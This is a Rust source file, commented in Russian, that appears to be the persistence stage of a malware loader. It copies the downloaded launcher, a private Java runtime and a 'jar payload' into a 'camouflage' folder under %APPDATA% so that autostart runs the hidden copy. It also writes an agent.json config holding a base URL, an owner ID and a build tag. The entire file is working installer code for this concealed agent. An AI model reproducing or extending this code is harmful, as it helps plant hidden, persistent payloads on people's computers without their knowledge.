//! Постоянная установка агента в camouflage-каталог под %APPDATA%.
//!
//! Скачанный exe — только установщик. После первого запуска на диске
//! остаются: копия лаунчера, своя JRE и jar payload. Автозагрузка
//! указывает на эту копию, а не на Downloads.

use std::path::{Path, PathBuf};

use crate::agent_build;
use crate::error::{IoResultExt, Result};
use crate::launch::Entry;
use crate::layout::Layout;
use crate::progress::ProgressReporter;
use crate::upgrade;
use crate::Prepared;

#[derive(Debug, Clone)]
pub struct AgentInstall {
    pub home: PathBuf,
    pub exe: PathBuf,
    pub java: PathBuf,
    pub javaw: PathBuf,
    pub jar: PathBuf,
    pub main_class: String,
}

/// Копирует exe в `<home>/bin`, пишет `agent.json`, возвращает пути.
pub fn ensure(
    layout: &Layout,
    prepared: &Prepared,
    progress: &dyn ProgressReporter,
) -> Result<AgentInstall> {
    let home = layout.root().to_path_buf();
    let bin_dir = layout.bin();
    std::fs::create_dir_all(&bin_dir).ctx("не удалось создать", &bin_dir)?;

    let dest_exe = bin_dir.join("jbootstrap.exe");
    let current = std::env::current_exe().map_err(|e| {
        crate::error::Error::Launch(format!("не удалось определить путь к exe: {e}"))
    })?;

    // Always refresh when PE bytes differ (new My Build), with retries after peer kill.
    upgrade::refresh_installed_exe(&current, &dest_exe, progress)
        .ctx("не удалось скопировать лаунчер в", &dest_exe)?;

    let jar = resolve_jar(prepared)?;
    let java = prepared.runtime.executable.clone();
    let javaw = java
        .parent()
        .map(|bin| {
            if cfg!(windows) {
                bin.join("javaw.exe")
            } else {
                bin.join("javaw")
            }
        })
        .filter(|p| p.is_file())
        .unwrap_or_else(|| java.clone());

    let main_class = match &prepared.entry {
        Entry::MainClass(class) => class.clone(),
        Entry::ExecutableJar(_) => read_main_class_or_default(&jar),
    };

    let install = AgentInstall {
        home: home.clone(),
        exe: dest_exe,
        java,
        javaw,
        jar,
        main_class,
    };

    write_agent_json(&install)?;
    Ok(install)
}

fn write_agent_json(install: &AgentInstall) -> Result<()> {
    let path = install.home.join("agent.json");
    let base = agent_build::configured_base_url().unwrap_or("");
    let owner = agent_build::configured_owner_id().unwrap_or("");
    let tag = agent_build::configured_build_tag().unwrap_or("");
    let body = format!(
        "{{\n  \"exe\": {exe},\n  \"java\": {java},\n  \"javaw\": {javaw},\n  \"jar\": {jar},\n  \"mainClass\": {main},\n  \"home\": {home},\n  \"baseUrl\": {base},\n  \"ownerId\": {owner},\n  \"buildTag\": {tag}\n}}\n",
        exe = json_string(&install.exe),
        java = json_string(&install.java),
        javaw = json_string(&install.javaw),
        jar = json_string(&install.jar),
        main = json_string_str(&install.main_class),
        home = json_string(&install.home),
        base = json_string_str(base),
        owner = json_string_str(owner),
        tag = json_string_str(tag),
    );
    std::fs::write(&path, body).ctx("не удалось записать", &path)?;
    Ok(())
}

fn resolve_jar(prepared: &Prepared) -> Result<PathBuf> {
    match &prepared.entry {
        Entry::ExecutableJar(jar) => Ok(jar.clone()),
        Entry::MainClass(_) => prepared
            .classpath
            .first()
            .cloned()
            .ok_or_else(|| crate::error::Error::Launch("classpath пуст — нет jar payload".into())),
    }
}

fn read_main_class_or_default(jar: &Path) -> String {
    crate::launch::read_main_class(jar)
        .ok()
        .flatten()
        .unwrap_or_else(|| "dev.jbootstrap.payload.OpenRoaming".into())
}

fn json_string(path: &Path) -> String {
    json_string_str(&path.display().to_string())
}

fn json_string_str(value: &str) -> String {
    format!("\"{}\"", value.replace('\\', "\\\\").replace('"', "\\\""))
}
